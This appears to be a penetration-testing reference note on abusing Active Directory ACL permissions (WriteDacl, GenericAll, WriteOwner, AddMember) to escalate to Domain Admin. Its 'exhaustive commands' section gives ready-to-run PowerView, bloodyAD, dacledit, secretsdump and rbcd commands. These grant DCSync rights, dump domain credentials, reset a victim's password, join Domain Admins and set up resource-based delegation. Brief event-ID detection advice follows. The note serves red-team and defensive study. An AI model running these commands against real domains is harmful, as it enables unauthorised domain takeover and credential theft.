---
note_id: AD-4A-04
title: "ACL abuse (GenericAll / WriteDACL / ForceChangePassword)"
type: technique
phase: privesc
mitre: [T1222, T1098]
impact_tier: standard
state_modifying: true
tools: [bloodyad, powerview, impacket]
canvas_node_id: 80c4ae56cb61
tags: [active-directory, technique, phase/privesc, mitre/T1222, mitre/T1098, state-modifying]
aliases: ["ACL abuse (GenericAll / WriteDACL / ForceChangePassword)"]
---

# ACL abuse (GenericAll / WriteDACL / ForceChangePassword)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1222 / T1098`  |  **Phase:** `privesc`  |  **Tools:** `bloodyad`, `powerview`, `impacket`
> **Detection:** 5136 — directory object modified.

---

### Affected object / attribute
**`nTSecurityDescriptor`** on any AD object: domain root, users, computers, groups, OUs, GPOs, AdminSDHolder.

### Concept (deep)
AD ACLs are the **permissions layer** of AD. BloodHound visualises dangerous ACEs as edges. Abuse of `GenericAll`, `GenericWrite`, `WriteDacl`, `WriteOwner`, `AddMember`, `AddKeyCredentialLink`, `ReadLAPSPassword`, `ReadGMSAPassword` turns a low-priv principal into a privileged one **without exploitation**. The most impactful edge is **`WriteDacl` on the domain object**, which allows granting yourself **DCSync rights**.

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[BloodHound ACL edge] --> B{Which ACE?}
    B -->|WriteDacl on domain| C[Grant self DCSync]
    B -->|GenericAll on user| D[ForceChangePassword / Shadow Creds]
    B -->|GenericAll on computer| E[RBCD]
    B -->|AddMember on group| F[Join privileged group]
    B -->|WriteOwner| G[Take ownership → WriteDacl]
    C --> H[Domain compromise]
    D --> H
    E --> H
    F --> H
    G --> H
```

### Exhaustive commands
```bash
# ── Enumerate ACLs with PowerView ────────────────────────────────────
Get-DomainObjectAcl -Identity "DC=corp,DC=local" -ResolveGUIDs |
  ? {$_.ObjectAceType -eq "DS-Replication-Get-Changes-All"}

# ── WriteDacl → DCSync ────────────────────────────────────────────────
python3 dacledit.py -action write -rights DCSync \
  -principal lowpriv -target-dn 'DC=corp,DC=local' \
  corp.local/admin:'Password123!' -dc-ip 10.10.10.5
impacket-secretsdump -just-dc corp.local/lowpriv:'Password123!'@10.10.10.5

# ── GenericAll on user → ForceChangePassword ─────────────────────────
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  set password victim 'NewP@ss1'

# ── AddMember on group ────────────────────────────────────────────────
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  add groupMember 'Domain Admins' lowpriv

# ── WriteOwner → GenericAll ───────────────────────────────────────────
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  set owner target lowpriv
# Then grant yourself GenericAll via the new ownership.

# ── GenericWrite on computer → RBCD ──────────────────────────────────
python3 rbcd.py -delegate-from 'PWN$' -delegate-to 'TARGET$' \
  -action write -dc-ip 10.10.10.5 corp.local/lowpriv:'Password123!'
```

### Impact
- **Ranked escalation to Domain Admin** via the shortest ACL path.
- **Persistence** via AdminSDHolder or SID History.

### Detection and defensive measures
- **5136** (`nTSecurityDescriptor` modified) on domain root, AdminSDHolder, and sensitive OUs.
- **4728/4732** group membership changes.
- **Baseline ACLs**; remove unnecessary `WriteDacl`/`GenericAll` from non-tier-0 principals.
- **Alert** on AdminSDHolder/domain-root ACL edits (Event 4662 with `WriteDacl`).

---

## Connections
- **Parent MOC:** [[04a - ACL, GPO, DNS & Sites Abuse]]
- **Downstream / Next Steps:** [[ResetNightmare]] *(reset / DACL)*
- **Tools Used:** [[bloodyAD]], [[PowerSploit]], [[impacket]]
- **Visual Map:** [[AD.canvas]]
